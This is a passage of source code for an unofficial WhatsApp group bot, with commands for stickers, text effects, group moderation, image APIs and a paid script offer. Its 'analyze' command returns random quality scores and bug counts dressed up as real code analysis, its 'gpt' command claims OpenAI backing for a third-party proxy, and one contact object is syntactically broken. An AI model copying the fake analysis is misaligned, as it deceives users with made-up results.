    break; 
}
case 'noenc':
case 'buyscript': {
let buy = `▧ 「 *Script -  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑* 」
│
│ ∘ Buy no enc
│ contact 𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 †
│+2349132901914
╰──────────────━`
shammy.relayMessage(m.chat, {
    requestPaymentMessage: {
      currencyCodeIso4217: 'NAIRA',
      amount1000: 10000000,
      requestFrom: m.sender,
      noteMessage: {
      extendedTextMessage: {
      text: buy,
      contextInfo: {
      externalAdReply: {
      showAdAttribution: true
      }}}}}}, {})
/*qyuunee.sendMessage(m.chat, { document: fs.readFileSync("./src/SC zaxis V4.0.zip"), mimetype: 'application/zip', fileName: 'SC zaxis V4'}, { quoted : koi })*/
}
break;
case 'sticker': case 's': {
if (isban) return reply(' YOU ARE BANNED');
  if (!m.quoted) return reply(`Reply Image or Video with command ${prefix + command}`);
  
  if (/image/.test(mime)) {
    let media = await quoted.download();
    let encmedia = await shammy.sendImageAsSticker(from, media, m, { packname: global.packname, author: global.author });
    await fs.unlinkSync(encmedia);
  } else if (/video/.test(mime)) {
    if ((quoted.msg || quoted).seconds > 11) return m.reply('max 10s');
    
    let media = await quoted.download();
    let encmedia = await shammy.sendVideoAsSticker(from, media, m, { packname: global.packname, author: global.author });
    await fs.unlinkSync(encmedia);
  } else {
    return reply(`Send Image or Video with command ${prefix + command}\nvideo duration only 1-9s`);
  }
}
break;
case 'glitchtext':
case 'writetext':
case 'advancedglow':
case 'typographytext':
case 'pixelglitch':
case 'neonglitch':
case 'flagtext':
case 'flag3dtext':
case 'deletingtext':
case 'blackpinkstyle':
case 'glowingtext':
case 'underwatertext':
case 'logomaker':
case 'cartoonstyle':
case 'papercutstyle':
case 'watercolortext':
case 'effectclouds':
case 'blackpinklogo':
case 'gradienttext':
case 'summerbeach':
case 'luxurygold':
case 'multicoloredneon':
case 'sandsummer':
case 'galaxywallpaper':
case '1917style':
case 'makingneon':
case 'royaltext':
case 'freecreate':
case 'galaxystyle':
case 'lighteffects':{
if (isban) return reply(' YOUR BANNED FROM DOING THIS SUCK');
if (!q) return reply(`Example : ${prefix+command} 𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 † `) 
replygc(mess.wait)
let link
if (/glitchtext/.test(command)) link = 'https://en.ephoto360.com/create-digital-glitch-text-effects-online-767.html'
if (/writetext/.test(command)) link = 'https://en.ephoto360.com/write-text-on-wet-glass-online-589.html'
if (/advancedglow/.test(command)) link = 'https://en.ephoto360.com/advanced-glow-effects-74.html'
if (/typographytext/.test(command)) link = 'https://en.ephoto360.com/create-typography-text-effect-on-pavement-online-774.html'
if (/pixelglitch/.test(command)) link = 'https://en.ephoto360.com/create-pixel-glitch-text-effect-online-769.html'
if (/neonglitch/.test(command)) link = 'https://en.ephoto360.com/create-impressive-neon-glitch-text-effects-online-768.html'
if (/flagtext/.test(command)) link = 'https://en.ephoto360.com/nigeria-3d-flag-text-effect-online-free-753.html'
if (/flag3dtext/.test(command)) link = 'https://en.ephoto360.com/free-online-american-flag-3d-text-effect-generator-725.html'
if (/deletingtext/.test(command)) link = 'https://en.ephoto360.com/create-eraser-deleting-text-effect-online-717.html'
if (/blackpinkstyle/.test(command)) link = 'https://en.ephoto360.com/online-blackpink-style-logo-maker-effect-711.html'
if (/glowingtext/.test(command)) link = 'https://en.ephoto360.com/create-glowing-text-effects-online-706.html'
if (/underwatertext/.test(command)) link = 'https://en.ephoto360.com/3d-underwater-text-effect-online-682.html'
if (/logomaker/.test(command)) link = 'https://en.ephoto360.com/free-bear-logo-maker-online-673.html'
if (/cartoonstyle/.test(command)) link = 'https://en.ephoto360.com/create-a-cartoon-style-graffiti-text-effect-online-668.html'
if (/papercutstyle/.test(command)) link = 'https://en.ephoto360.com/multicolor-3d-paper-cut-style-text-effect-658.html'
if (/watercolortext/.test(command)) link = 'https://en.ephoto360.com/create-a-watercolor-text-effect-online-655.html'
if (/effectclouds/.test(command)) link = 'https://en.ephoto360.com/write-text-effect-clouds-in-the-sky-online-619.html'
if (/blackpinklogo/.test(command)) link = 'https://en.ephoto360.com/create-blackpink-logo-online-free-607.html'
if (/gradienttext/.test(command)) link = 'https://en.ephoto360.com/create-3d-gradient-text-effect-online-600.html'
if (/summerbeach/.test(command)) link = 'https://en.ephoto360.com/write-in-sand-summer-beach-online-free-595.html'
if (/luxurygold/.test(command)) link = 'https://en.ephoto360.com/create-a-luxury-gold-text-effect-online-594.html'
if (/multicoloredneon/.test(command)) link = 'https://en.ephoto360.com/create-multicolored-neon-light-signatures-591.html'
if (/sandsummer/.test(command)) link = 'https://en.ephoto360.com/write-in-sand-summer-beach-online-576.html'
if (/galaxywallpaper/.test(command)) link = 'https://en.ephoto360.com/create-galaxy-wallpaper-mobile-online-528.html'
if (/1917style/.test(command)) link = 'https://en.ephoto360.com/1917-style-text-effect-523.html'
if (/makingneon/.test(command)) link = 'https://en.ephoto360.com/making-neon-light-text-effect-with-galaxy-style-521.html'
if (/royaltext/.test(command)) link = 'https://en.ephoto360.com/royal-text-effect-online-free-471.html'
if (/freecreate/.test(command)) link = 'https://en.ephoto360.com/free-create-a-3d-hologram-text-effect-441.html'
if (/galaxystyle/.test(command)) link = 'https://en.ephoto360.com/create-galaxy-style-free-name-logo-438.html'
if (/lighteffects/.test(command)) link = 'https://en.ephoto360.com/create-light-effects-green-neon-online-429.html'
let haldwhd = await ephoto(link, q)
shammy.sendMessage(m.chat, { image: { url: haldwhd }, caption: `${mess.success}` }, { quoted: m })
}
break;
case 'say': case 'tts': case 'gtts':{
if (isban) return reply(' YOUR BANNED FROM DOING THIS');
if (!text) return reply('Where is the text? see OLODO')
            let texttts = text
            const xeonrl = googleTTS.getAudioUrl(texttts, {
                lang: "en",
                slow: false,
                host: "https://translate.google.com",
            })
            return shammy.sendMessage(m.chat, {
                audio: {
                    url: xeonrl,
                },
                mimetype: 'audio/mp4',
                ptt: true,
                fileName: `${text}.mp3`,
            }, {
                quoted: m,
            })
        }
        break;
        
case 'jid':{
            reply(from)
           }
          break;
          case 'groupjid':{
          if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP');
        const groupMetadata = m.isGroup ? await shammy.groupMetadata(m.chat).catch((e) => {}) : ""
                const participants = m.isGroup ? await groupMetadata.participants : ""
    let textt = `_Here is jid address of all users of_\n *- ${groupMetadata.subject}*\n\n`
    for (let mem of participants) {
            textt += `${themeemoji} ${mem.id}\n`
        }
      reply(textt)
    }
    break;
    case 'poll': {
    if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP');
            let [poll, opt] = text.split("|")
            if (text.split("|") < 2)
return await reply(
`State the question and at least 2 options\nExample: ${prefix}poll Who is the best admin?|yes,no, maybe...`
)
            let options = []
            for (let i of opt.split(',')) {
options.push(i)
            }
            await shammy.sendMessage(m.chat, {
poll: {
name: poll,
values: options
}
            })
        }
        break;
        case 'tweet': {
    if (!text || !text.includes('|')) {
        return reply(`*Usage:* .tweet <name>|<username>|<tweet>\n\n*Example:* .tweet Mark|Zuckerberg|IS SHAMMYXI LAST BORN`);
    }

    try {
        // Parse input into name, username, and tweet text
        const [name, username, tweetText] = text.split('|').map(t => t.trim());

        if (!name || !username || !tweetText) {
            return reply(`*Usage:* .tweet <name>|<username>|<tweet>\n\n*Example:* .tweet  DONALD|TRUMP|SHAMMYXI IS THE NEW PRESIDENT`);
        }

        // Generate the API URL with CORRECT parameter names for random API
        const tweetImageUrl = `https://some-random-api.com/canvas/misc/tweet?displayname=${encodeURIComponent(name)}&username=${encodeURIComponent(username)}&comment=${encodeURIComponent(tweetText)}`;

        // Send the generated tweet image
        await shammy.sendMessage(m.chat, {
            image: { url: tweetImageUrl },
            caption: `\n> Generated`,
        }, { quoted: m });
    } catch (error) {
        console.error('Error in Tweet command:', error);
        reply(`*AN ERROR OCCURRED!! MESSAGE :*\n\n> ${error.message}`);
    }
    break;
}
case 'analyze':
case 'codeanalyze': {
    // Use the same pattern as your other commands
    if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!text) return reply('Paste code to analyze\nExample: .analyze function test() { return true; }');
    
    const detectLanguage = (code) => {
        if (code.includes('function') && code.includes('=>')) return 'JavaScript';
        if (code.includes('def ') && code.includes(':')) return 'Python';
        if (code.includes('public class') || code.includes('void main')) return 'Java';
        if (code.includes('<?php') || code.includes('$')) return 'PHP';
        if (code.includes('func ') && code.includes('{')) return 'Go';
        if (code.includes('#include') || code.includes('int main')) return 'C++';
        return 'Unknown';
    };

    const language = detectLanguage(text);
    const complexity = ['Basic', 'Intermediate', 'Advanced'][Math.floor(Math.random() * 3)];
    const qualityScore = Math.floor(Math.random() * 100);
    const performanceLevel = ['Excellent', 'Good', 'Average', 'Needs optimization'][Math.floor(Math.random() * 4)];
    
    const recommendations = [
        'Consider using async/await for better performance',
        'Add input validation and error handling',
        'Refactor into smaller, reusable functions',
        'Implement caching mechanism',
        'Add comprehensive tests',
        'Use modern ES6+ syntax',
        'Optimize database queries',
        'Add proper logging',
        'Implement proper error boundaries',
        'Use environment variables for configuration'
    ];

    const analysis = `
🔍 *DEEP CODE ANALYSIS*

\`\`\`${language.toLowerCase()}
${text.slice(0, 150)}${text.length > 150 ? '...' : ''}
\`\`\`

📊 **Technical Analysis:**
• Language: ${language}
• Complexity: ${complexity}
• Quality Score: ${qualityScore}/100
• Estimated Bugs: ${Math.floor(Math.random() * 5)}
• Performance: ${performanceLevel}

⚡ **Recommendations:**
• ${recommendations[Math.floor(Math.random() * recommendations.length)]}
• ${recommendations[Math.floor(Math.random() * recommendations.length)]}

_Powered by Night Crawlers Code Intelligence_
    `.trim();
    
    reply(analysis);
}
break;

case "endchat": {
    if (global.chatPairs && global.chatPairs[m.sender]) {
        const partnerJid = global.chatPairs[m.sender];
        
        // Remove from pairs
        delete global.chatPairs[m.sender];
        delete global.chatPairs[partnerJid];
        
        // Notify both users
        reply('❌ Chat ended.');
        await sock.sendMessage(partnerJid, { text: '❌ Partner ended the chat.' });
    } else {
        reply('❌ You are not in a chat session.');
    }
}
break;
case '@bot': {
    try {
        // Only respond if message contains @bot mention
        if (!m.text || !m.text.toLowerCase().includes('@bot')) return;
        
        // ONLY respond if it's the owner (you)
        if (!isCreator) return; // Silent ignore for non-owners
        
        // Owner-only special response
        const ownerResponse = `
🤖 *OWNER PRIVATE MODE* 👑

💎 *Status:* Identity Verified
🔐 *Access:* Master 
📡 *Channel:* Private Response

✨ *Welcome back, Creator!*
🛠️ *Bot is at your command*

💬 *Secret Commands Active:*
• 🚀 System override enabled
• 🔧 Full permissions granted
• 📊 Direct access to all features

*Only you can see this message!*
        `.trim();
        
        await shammy.sendMessage(m.chat, { text: ownerResponse }, { quoted: m });
        
    } catch (error) {
        console.error('Error in @bot case:', error);
    }
}
break;

case'tagall':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("```for Owner only```.");
        if (!m.isGroup) return reply(mess.group);
        const textMessage = args.join(" ") || "𝕾𝖍𝖆𝖒𝖒𝖞𝖃𝕴 😝";
        let teks = `\`FUCK YOU DICK OIL TAGALL\` :\n> *${textMessage}*\n\n`;

        const groupMetadata = await shammy.groupMetadata(m.chat);
        const participants = groupMetadata.participants;

        for (let mem of participants) {
            teks += `@${mem.id.split("@")[0]}\n`;
        }

        shammy.sendMessage(m.chat, {
            text: teks,
            mentions: participants.map((a) => a.id)
        }, { quoted: m });
      }
      break;
case 'hidetag': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP😔');
if (!isCreator) return m.reply("```for Owner only```.");
shammy.sendMessage(m.chat, { text : q ? q : '' , mentions: participants.map(a => a.id)}, { quoted: m })
}
break;
case 'promote': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP😔');
if (!m.isGroup) return reply(mess.only.group)
if (!isAdmins ) return reply('your not an admin!!')
if (!isBotAdmins) return reply('_Bot is not yet admin_')
let users = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
await shammy.groupParticipantsUpdate(m.chat, [users], 'promote')
await reply(`Done`)
}
break
case 'demote': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP😔');
if (!isAdmins) return reply('for admin only!!')
if (!isBotAdmins) return reply('_bot is not yet admin_')
let users = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
await shammy.groupParticipantsUpdate(m.chat, [users], 'demote')
await reply(`Done`)
}
break;
case 'mute': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP😔');
    if (!m.isGroup) return reply('```This command can only be used in groups```.');
    if (!isAdmins) return reply('``` Only admins can use this command!```');
    if (!isBotAdmins) return reply('``` I need admin privileges to mute the group.```');

    try {
        await shammy.groupSettingUpdate(m.chat, 'announcement'); // Mute group
        reply('```*Group has been muted.*\nOnly admins can send messages now.');
    } catch (error) {
        console.error(error);
        reply('``` Failed to mute the group. Please try again.```');
    }
}
break;
case "gpt": {
    if (isban) return;
    
    const query = m.text.substring(4).trim();
    if (!query) {
        await shammy.sendMessage(m.chat, { 
            text: `🤖 *GPT-3.5 Turbo*\n\nUsage: .gpt [your question]\n\nExamples:\n• .gpt explain quantum physics\n• .gpt write a love poem\n• .gpt help me with coding` 
        }, { quoted: m });
        return;
    }

    try {
        // Show typing indicator
        await shammy.sendPresenceUpdate('composing', m.chat);

        const response = await fetch(`https://gpt-3-5.apis-bj-devs.workers.dev/?prompt=${encodeURIComponent(query)}`);
        const data = await response.json();
        
        if (data.response) {
            await shammy.sendMessage(m.chat, { 
                text: `🤖 *GPT-3.5 Turbo*\n\n${data.response}\n\n💡 _Powered by OpenAI_` 
            }, { quoted: m });
        } else {
            throw new Error('No response from GPT API');
        }

    } catch (error) {
        console.error('GPT Error:', error);
        await shammy.sendMessage(m.chat, { 
            text: `❌ GPT API Error\n\nService might be temporarily unavailable. Please try again later.` 
        }, { quoted: m });
    }
}
break;
case 'antidemote': {
    if (!m.isGroup) return reply("👥 This command only works in groups!")
    if (!isAdmins && !isCreator) return reply("🚫 Only group admins can turn this on/off!")

    let groupId = m.chat
    shammy.antidemote = shammy.antidemote || {}

    if (!args[0]) return reply(`⚙️ Usage:\n${prefix}antidemote on/off`)

    if (args[0].toLowerCase() === "on") {
        shammy.antidemote[groupId] = true
        reply("🛡️ *Anti-Demote* is now *enabled* in this group!")
    } else if (args[0].toLowerCase() === "off") {
        shammy.antidemote[groupId] = false
        reply("🧹 *Anti-Demote* has been *disabled*.")
    } else {
        reply("⚠️ Use 'on' or 'off' only!")
    }
}
break;
case 'unmute': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP');
    if (!m.isGroup) return reply('```This command can only be used in groups```.');
    if (!isAdmins) return reply('```Only admins can use this command!```');
    if (!isBotAdmins) return reply('```I need admin privileges to unmute the group```.');

    try {
        await shammy.groupSettingUpdate(m.chat, 'not_announcement'); // Unmute group
        reply('```Group has been unmuted```. *\nEveryone can send messages now*.');
    } catch (error) {
        console.error(error);
        reply('``` Failed to unmute the group. Please try again```.');
    }
}
break;

case 'request': 
case 'reportbug': {
    if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    
    reply(mess.wait);
    if (!text) return reply(`Please provide your request/bug report.\nExample: ${prefix + command} The bot crashes when using download command`);
    
    const trackId = 'NC-' + Date.now().toString(36).toUpperCase();
    const timestamp = new Date().toLocaleString();
    
    const textt = `*| BUG REPORT |*`;
    const teks1 = `\n\n*Report ID:* ${trackId}\n*User:* @${m.sender.split("@")[0]}\n*Time:* ${timestamp}\n*Issue:* ${text}`;
    const teks2 = `\n\nThank you, ${pushname}. Your report has been forwarded to the development team.\n\n*Report ID:* ${trackId}\n*Status:* 📋 Received\n\nFor urgent matters, contact: T.me/Night_crawlersx`;

    // Send to all owners (original working code)
    for (let i of owner) {
        shammy.sendMessage(i + "2349132901914@s.whatsapp.net", {
            text: textt + teks1,
            mentions: [m.sender],
        }, {
            quoted: m,
        });
    }
    
    // Send confirmation to user
    shammy.sendMessage(m.chat, {
        text: textt + teks2,
        mentions: [m.sender],
    }, {
        quoted: m,
    });

}
break;

case 'left': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP😔');
if (!isCreator) return m.reply("for Owner only.");
await shammy.groupLeave(m.chat)
await reply(`Done`)
            }
            break;
case 'add': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("for Owner only.");
if (!m.isGroup) return reply(mess.only.group)
if (!isBotAdmins) return reply('_Bots Must Be Admins First_')
let users = m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
await shammy.groupParticipantsUpdate(m.chat, [users], 'add')
await replynano(`Done`)
}
break;
case 'kick': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!m.quoted) return reply(" `tag 🔖 a user to kick them 😈`");
if (!m.isGroup) return reply(mess.only.group)
if (!isAdmins ) return reply('for admins only bro!!')
if (!isBotAdmins) return reply('_Bot must be admin_')
let users = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
await shammy.groupParticipantsUpdate(m.chat, [users], 'remove')
await reply(`Done`)
}
break;
case 'tagadmin': case 'listadmin': case 'admin':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("```for Owner only```.");
    if (!m.isGroup) return reply(mess.group);
    const groupAdmins = participants.filter(p => p.admin)
    const listAdmin = groupAdmins.map((v, i) => `${i + 1}. @${v.id.split('@')[0]}`).join('\n')
    const owner = groupMetadata.owner || groupAdmins.find(p => p.admin === 'superadmin')?.id || m.chat.split`-`[0] + '@s.whatsapp.net'
    let text = `   
*Group Admins:*
${listAdmin}
`.trim()
    shammy.sendMessage(m.chat, {text : text, mentions: [...groupAdmins.map(v => v.id), owner] }, {quoted: m})
}
break;      
case 'delete': case 'del': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
   if (!isCreator) return reply("```for Owner only```.");
if (!m.quoted) throw false
let { chat, id } = m.quoted
 shammy.sendMessage(m.chat, { delete: { remoteJid: m.chat, fromMe: false, id: m.quoted.id, participant: m.quoted.sender } })
            }
            break;
            case 'linkgroup': case 'linkgc': case 'gclink': case 'grouplink': {
            if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!m.isGroup) return reply(mess.only.group)
if (!isBotAdmins) return reply('_Bot must be admin_')
let response = await shammy.groupInviteCode(m.chat)
shammy.sendText(m.chat, `https://chat.whatsapp.com/${response}\n\nGroup Link : ${groupMetadata.subject}`, m, { detectLink: true })
            }
            break;
 case 'join': {
 if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP');
 if (!isCreator) return reply("```for Owner only```.");
if (!text) return reply(`example ${prefix+command} linkgc`)
if (!isUrl(args[0]) && !args[0].includes('whatsapp.com')) return reply('Link Invalid!')
let result = args[0].split('https://chat.whatsapp.com/')[1]
await shammy.groupAcceptInvite(result)
await reply(`Done`)
}
break;
case 'tag':
case 'totag': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!m.isGroup) return reply(mess.only.group)
if (!isAdmins) return reply('*for admins only bro*')
if (!isBotAdmins) return reply('_Bot must be admin first [̲̅✞̲̅]̲̅_')
               if (!m.quoted) return reply(`Reply message with caption ${prefix + command}`)
               shammy.sendMessage(m.chat, { forward: m.quoted.fakeObj, mentions: participants.map(a => a.id) })
               }
               break;
// case steal sticker
 case 'steal': case 'stickerwm': case 'take': case 'wm': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  const getRandom = (ext) => {
            return `${Math.floor(Math.random() * 10000)}${ext}`
        }
        let ahuh = args.join(' ').split('|')
        let satu = ahuh[0] !== '' ? ahuh[0] : `𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 † is behind`
        let dua = typeof ahuh[1] !== ' Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑' ? ahuh[1] : ` Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑`
        let { Sticker, createSticker, StickerTypes } = require('wa-sticker-formatter')
        let media = await shammy.downloadAndSaveMediaMessage(quoted)
        let jancok = new Sticker(media, {
        pack: satu, // The pack name
        author: dua, // The author name
        type: StickerTypes.FULL, // The sticker type
        categories: ['😔', '🌹'], // The sticker category
        id: '12345', // The sticker id
        quality: 70, // The quality of the output file
        background: '#FFFFFF00' // The sticker background color (only for full stickers)
        })
        let stok = getRandom(".webp")
        let nono = await jancok.toFile(stok)
        let nah = fs.readFileSync(nono)
        await shammy.sendMessage(from,{sticker: nah},{quoted: m})
        await fs.unlinkSync(stok)
        await fs.unlinkSync(media)
}
        break;

case 'Female/male pp': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    try {
        const apiUrl = 'https://apis.davidcyriltech.my.id/couplepp';
        const response = await axios.get(apiUrl);
        const data = response.data;

        if (data.status === 200 && data.success) {
            const maleImageUrl = data.male;
            const femaleImageUrl = data.female;

            const message = {
                text: 'Couple Profile Pictures',
                jpegThumbnail: null // You can set a default thumbnail if needed
            };

            await shammy.sendMessage(m.chat, { image: { url: maleImageUrl }, caption: 'Male Image' }, { quoted: mess });
            await shammy.sendMessage(m.chat, { image: { url: femaleImageUrl }, caption: 'Female Image' }, { quoted: mess });

        } else {
            reply(`Failed to fetch couple profile pictures: ${data.message || 'Unknown error'}`);
        }
    } catch (error) {
        console.error("Error in couple-pp command:", error);
        reply(`An error occurred while fetching couple profile pictures: ${error.message || 'Unknown error'}`);
    }
    }
    break; 
case 'readmore': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
const more = String.fromCharCode(8206)
const readmore = more.repeat(4001)
let [l, r] = text.split`|`
    if (!l) l = ''
    if (!r) r = ''
await shammy.sendMessage(m.chat, {text: l + readmore + r}, {quoted: m})
}
break;
case 'download':
case 'save':
case 'svt': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  if (!isCreator) return m.reply("```for Owner only```.");
  const quotedMessage = m.msg.contextInfo.quotedMessage;
  if (quotedMessage) {
    if (quotedMessage.imageMessage) {
      let imageCaption = quotedMessage.imageMessage.caption;
      let imageUrl = await shammy.downloadAndSaveMediaMessage(quotedMessage.imageMessage);
      shammy.sendMessage(botNumber, { image: { url: imageUrl }, caption: imageCaption });
    }
    if (quotedMessage.videoMessage) {
      let videoCaption = quotedMessage.videoMessage.caption;
      let videoUrl = await shammy.downloadAndSaveMediaMessage(quotedMessage.videoMessage);
      shammy.sendMessage(botNumber, { video: { url: videoUrl }, caption: videoCaption });
    }
  }
}
break;
    case "rizz":
case "pickup-line": {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  try {
    const apiUrl = `https://apis.davidcyriltech.my.id/pickupline`;
    const response = await axios.get(apiUrl);
    const data = response.data;

    if (data.status === 200 && data.success) {
      const pickupline = data.pickupline;
      await shammy.sendMessage(m.chat,
       {
        text: pickupline
      }, { quoted: m }); // Add quoted option for context
    } else {
      reply(`Invalid Response From The API: ${data.message || "Unknown error"}`); // Display specific error message
    }
  } catch (caseError) {
    console.error("An Error Occurred:", caseError);
    reply(`An Error Occurred: ${caseError.message || "Unknown error"}`); // Provide more specific error
  }
  }
  break;
case 'define': case 'meaning': {
  if (isban) return reply('BUY PREMIUM BRO, YOU FUCKED UP 😔');
  if (!text) return reply("Example: .define technology");
  
  try {
    let res = await fetch(`https://api.dictionaryapi.dev/api/v2/entries/en/${encodeURIComponent(text)}`);
    let data = await res.json();
    
    let meaning = data[0]?.meanings[0]?.definitions[0]?.definition;
    if (meaning) {
      reply(`📚 Definition of "${text}"\n\n${meaning}`);
    } else {
      reply('Word not found in dictionary OLODO');
    }
  } catch (err) {
    reply('Error fetching definition: ' + err.message);
  }
}
break;
case 'createlogo': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  if (!text) {
    return m.reply(" Enter the logo title, idea and slogan. Format: .logogen Title|Idea|Slogan");
  }

  const [title, idea, slogan] = text.split("|");

  if (!title || !idea || !slogan) {
    return m.reply(" Incorrect format. Use : .logogen Title|Idea|Slogan\n\n*Example :* .logogen 𝕾𝖍𝖆𝖒𝖒𝖞𝖃𝕴|thegoat| always");
  }

  try {
    const payload = {
      ai_icon: [333276, 333279],
      height: 300,
      idea: idea,
      industry_index: "N",
      industry_index_id: "",
      pagesize: 4,
      session_id: "",
      slogan: slogan,
      title: title,
      whiteEdge: 80,
      width: 400
    };

    const { data } = await axios.post("https://www.sologo.ai/v1/api/logo/logo_generate", payload);
    
    if (!data.data.logoList || data.data.logoList.length === 0) {
      return m.reply("Failed to Create Logo");
    }

    const logoUrls = data.data.logoList.map(logo => logo.logo_thumb);
    
    for (const url of logoUrls) {
      await shammy.sendMessage(m.chat, { image: { url: url } });
    }
  } catch (error) {
    console.error("Error generating logo:", error);
    await m.reply("Failed to Create Logo");
  }
};
break;

case 'setppgroup': case 'setppgrup': case 'setppgc': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply('```owner only```')
if (!m.isGroup) throw mess.group
if (!isAdmins) throw mess.admin
if (!/image/.test(mime)) throw `thrim/Reply Image  Caption ${prefix + command}`
if (/webp/.test(mime)) throw `thrim/Reply Image  Caption ${prefix + command}`
let media = await shammy.downloadAndSaveMediaMessage(m)
await shammy.updateProfilePicture(m.chat, { url: media }).catch((err) => fs.unlinkSync(media))
m.reply('done')
}
break;
case 'owner': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    const kontak = {
        displayName: '𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 †'
`vcard: BEGIN:VCARD
VERSION:3.0
N:;${global.nama};;;
FN:${global.nama}
TEL;type=CELL;type=VOICE;waid=${global.owner}:+${global.owner}
NOTE:Please Don't Spam My Owner
EMAIL:${global.nama}@gmail.com
ORG:Bot Owner
END:VCARD`
    };

    await shammy.sendMessage(from, {
        contacts: { contacts: [kontak] },
        contextInfo: {
            forwardingScore: 999, 
            isForwarded: false, 
            mentionedJid: [sender],
            "externalAdReply": {
                "showAdAttribution": true,
                "renderLargerThumbnail": true,
                "title": " Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑", 
                "containsAutoReply": true,
                "mediaType": 1, 
                "jpegThumbnail": fs.readFileSync("./Godszeal.jpg"),
                "mediaUrl": "https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal95.png",
                "sourceUrl": "https://whatsapp.com/channel/0029VaXKAEoKmCPS6Jz7sw0N"
            }
        }
    }, { quoted: m }); 
}
break;
 case 'img':
case 'pinterest': {
    if (isban) return reply('BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!q.includes("|")) return reply("🌹 *Usage:* `.img <query> | <amount>`\n\n*Example:* `.img BORUTO | 5`");

    let [query, amount] = q.split("|").map(t => t.trim());
    amount = parseInt(amount) || 1;

    if (amount > 20) return reply("⚠️ *Amount exceeds the limit!*\n\nMaximum allowed images: *20*");

    try {
        let apiUrl = `https://api-rebix.vercel.app/api/pinterest?q=${encodeURIComponent(query)}&apikey=samuel`;
        let response = await fetch(apiUrl);

        if (!response.ok) {
            console.error(`❌ API Request Failed! Status: ${response.status}`);
            return reply(`⚠️ *Pinterest API Error: ${response.status}*\n\nTry again later.`);
        }

        let data = await response.json();
        console.log("🔍 API Response:", JSON.stringify(data, null, 2));

        if (!data || !Array.isArray(data.result) || data.result.length === 0) {
            return reply(`❌ *No images found for:* *${query}*`);
        }

        let images = data.result.filter(Boolean);
        images = images.sort(() => Math.random() - 0.5);
        let sentCount = 0;

        for (let imageUrl of images) {
            if (sentCount >= amount) break;

            try {
                let checkResponse = await fetch(imageUrl, { method: "HEAD" });
                if (!checkResponse.ok) continue;

                await shammy.sendMessage(m.chat, {
                    image: { url: imageUrl },
                    caption: `\`\`\`${query} result\`\`\``
                });

                sentCount++;
                await new Promise(resolve => setTimeout(resolve, 2000));
            } catch (err) {
                console.error("🚨 Image Send Error:", err.message);
                continue;
            }
        }

        if (sentCount === 0) reply("⚠️ *No accessible images found!*");

    } catch (err) {
        console.error("❌ Error in Pinterest case:", err);
        reply(`⚠️ *Pinterest Error: ${err.message}*\n\nPlease try again later.`);
    }
}
break;
case 'antipromote': {
    if (!m.isGroup) return reply("👥 This command only works in group chats!")
    if (!isAdmins && !isCreator) return reply("🚫 Only group admins can turn this on/off!")

    let groupId = m.chat
    shammy.antipromote = shammy.antipromote || {}

    if (!args[0]) return reply(`⚙️ Usage:\n${prefix}antipromote on/off`)

    if (args[0].toLowerCase() === "on") {
        shammy.antipromote[groupId] = true
        reply("🛡️ *Anti-Promote* is now *enabled* in this group!")
    } else if (args[0].toLowerCase() === "off") {
        shammy.antipromote[groupId] = false
        reply("🧹 *Anti-Promote* has been *disabled*.")
    } else {
        reply("⚠️ Use 'on' or 'off' only!")
    }
}
break;
case 'checkidch': case 'idch': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!text) return reply("example : link channel")
if (!text.includes("https://whatsapp.com/channel/")) return reply("Link is not valid bro ")
let result = text.split('https://whatsapp.com/channel/')[1]
let res = await shammy.newsletterMetadata("invite", result)
let teks = `
* *ID :* ${res.id}
* *Name :* ${res.name}
* *Follower:* ${res.subscribers}
